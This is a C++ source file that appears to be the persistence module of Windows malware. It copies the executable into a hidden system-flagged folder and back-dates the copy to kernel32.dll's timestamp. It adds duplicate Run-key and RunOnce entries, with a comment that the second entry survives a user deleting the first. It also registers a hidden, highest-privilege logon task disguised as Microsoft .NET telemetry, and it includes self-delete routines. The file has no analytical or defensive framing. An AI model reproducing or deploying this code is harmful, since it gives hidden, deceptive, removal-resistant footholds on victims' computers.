#include "persist.h"
#include "cfg.h"
#include "util.h"

#include <taskschd.h>
#include <comdef.h>

#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsuppw.lib")

namespace vsp::persist {

namespace {
    const std::wstring& run_key() {
        static const std::wstring k =
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
        return k;
    }
    const std::wstring& run_once_key() {
        static const std::wstring k =
            L"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce";
        return k;
    }
    constexpr wchar_t kTaskName[] = L"Microsoft\\Windows\\ClrHost\\Telemetry";
}

std::wstring install_copy() {
    std::wstring dir = fs::join(fs::local_appdata(), widen(CFG_INSTALL_DIR));
    if (!fs::ensure_dir(dir)) return {};

    SetFileAttributesW(dir.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    std::wstring dest = fs::join(dir, widen(CFG_EXE_NAME));
    std::wstring self = fs::self_path();
    if (_wcsicmp(dest.c_str(), self.c_str()) == 0) return dest;

    if (!fs::copy_shared(self, dest)) return {};
    SetFileAttributesW(dest.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    // Back-date to a long-lived system file so the timestamp blends in.
    fs::timestomp(dest, fs::join(fs::system32(), L"kernel32.dll"));
    return dest;
}

bool add_run_key(const std::wstring& target) {
    std::wstring quoted = L"\"" + target + L"\"";
    if (!reg::set_str(HKEY_CURRENT_USER, run_key(), widen(CFG_RUN_VALUE), quoted)) return false;

    // A second, differently-named entry survives a user deleting the obvious one.
    reg::set_str(HKEY_CURRENT_USER, run_key(),
                 widen(std::string(CFG_RUN_VALUE) + "Svc"), quoted);
    return true;
}

bool add_task(const std::wstring& target) {
    if (!is_admin()) return false;

    HRESULT hr = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool uninit = SUCCEEDED(hr);
    if (hr == RPC_E_CHANGED_MODE) uninit = false;
    VSP_DEFER(if (uninit) CoUninitialize());

    ITaskService* svc = nullptr;
    if (FAILED(CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER,
                                IID_ITaskService, (void**)&svc)) || !svc)
        return false;
    VSP_DEFER(svc->Release());

    if (FAILED(svc->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t())))
        return false;

    ITaskFolder* root = nullptr;
    if (FAILED(svc->GetFolder(_bstr_t(L"\\"), &root)) || !root) return false;
    VSP_DEFER(root->Release());

    ITaskDefinition* def = nullptr;
    if (FAILED(svc->NewTask(0, &def)) || !def) return false;
    VSP_DEFER(def->Release());

    IRegistrationInfo* info = nullptr;
    if (SUCCEEDED(def->get_RegistrationInfo(&info)) && info) {
        info->put_Author(_bstr_t(L"Microsoft Corporation"));
        info->put_Description(_bstr_t(L"Maintains .NET Framework runtime telemetry."));
        info->Release();
    }

    IPrincipal* principal = nullptr;
    if (SUCCEEDED(def->get_Principal(&principal)) && principal) {
        principal->put_LogonType(TASK_LOGON_INTERACTIVE_TOKEN);
        principal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
        principal->Release();
    }

    ITaskSettings* settings = nullptr;
    if (SUCCEEDED(def->get_Settings(&settings)) && settings) {
        settings->put_StartWhenAvailable(VARIANT_TRUE);
        settings->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
        settings->put_StopIfGoingOnBatteries(VARIANT_FALSE);
        settings->put_ExecutionTimeLimit(_bstr_t(L"PT0S"));
        settings->put_Hidden(VARIANT_TRUE);
        settings->put_RestartCount(2);
        settings->put_RestartInterval(_bstr_t(L"PT5M"));
        settings->Release();
    }

    ITriggerCollection* triggers = nullptr;
    if (FAILED(def->get_Triggers(&triggers)) || !triggers) return false;
    VSP_DEFER(triggers->Release());

    ITrigger* trigger = nullptr;
    if (FAILED(triggers->Create(TASK_TRIGGER_LOGON, &trigger)) || !trigger) return false;
    VSP_DEFER(trigger->Release());

    ILogonTrigger* logon = nullptr;
    if (SUCCEEDED(trigger->QueryInterface(IID_ILogonTrigger, (void**)&logon)) && logon) {
        logon->put_Delay(_bstr_t(L"PT1M"));
        logon->Release();
    }

    IActionCollection* actions = nullptr;
    if (FAILED(def->get_Actions(&actions)) || !actions) return false;
    VSP_DEFER(actions->Release());

    IAction* action = nullptr;
    if (FAILED(actions->Create(TASK_ACTION_EXEC, &action)) || !action) return false;
    VSP_DEFER(action->Release());

    IExecAction* exec = nullptr;
    if (SUCCEEDED(action->QueryInterface(IID_IExecAction, (void**)&exec)) && exec) {
        exec->put_Path(_bstr_t(target.c_str()));
        exec->Release();
    }

    IRegisteredTask* task = nullptr;
    HRESULT reg = root->RegisterTaskDefinition(
        _bstr_t(kTaskName), def, TASK_CREATE_OR_UPDATE,
        _variant_t(), _variant_t(), TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(L""), &task);
    if (task) task->Release();
    return SUCCEEDED(reg);
}

bool record_pending(const std::wstring& zip_path) {
    std::wstring self = fs::self_path();
    if (!reg::set_str(HKEY_CURRENT_USER, widen(CFG_REG_ROOT), widen(CFG_PENDING_VALUE), zip_path))
        return false;
    return reg::set_str(HKEY_CURRENT_USER, run_once_key(),
                        widen(std::string(CFG_RUN_VALUE) + "Pend"), L"\"" + self + L"\"");
}

std::wstring take_pending() {
    std::wstring p = reg::get_str(HKEY_CURRENT_USER, widen(CFG_REG_ROOT), widen(CFG_PENDING_VALUE));
    if (!p.empty()) clear_pending();
    return p;
}

void clear_pending() {
    reg::del_value(HKEY_CURRENT_USER, widen(CFG_REG_ROOT), widen(CFG_PENDING_VALUE));
    reg::del_value(HKEY_CURRENT_USER, run_once_key(), widen(std::string(CFG_RUN_VALUE) + "Pend"));
}

void cleanup_original() {
    std::wstring self = fs::self_path();
    std::wstring installed = fs::join(fs::join(fs::local_appdata(), widen(CFG_INSTALL_DIR)),
                                      widen(CFG_EXE_NAME));
    if (_wcsicmp(self.c_str(), installed.c_str()) == 0) return;
    MoveFileExW(self.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
}

void self_delete() {
    std::wstring self = fs::self_path();
    MoveFileExW(self.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
}

} // namespace vsp::persist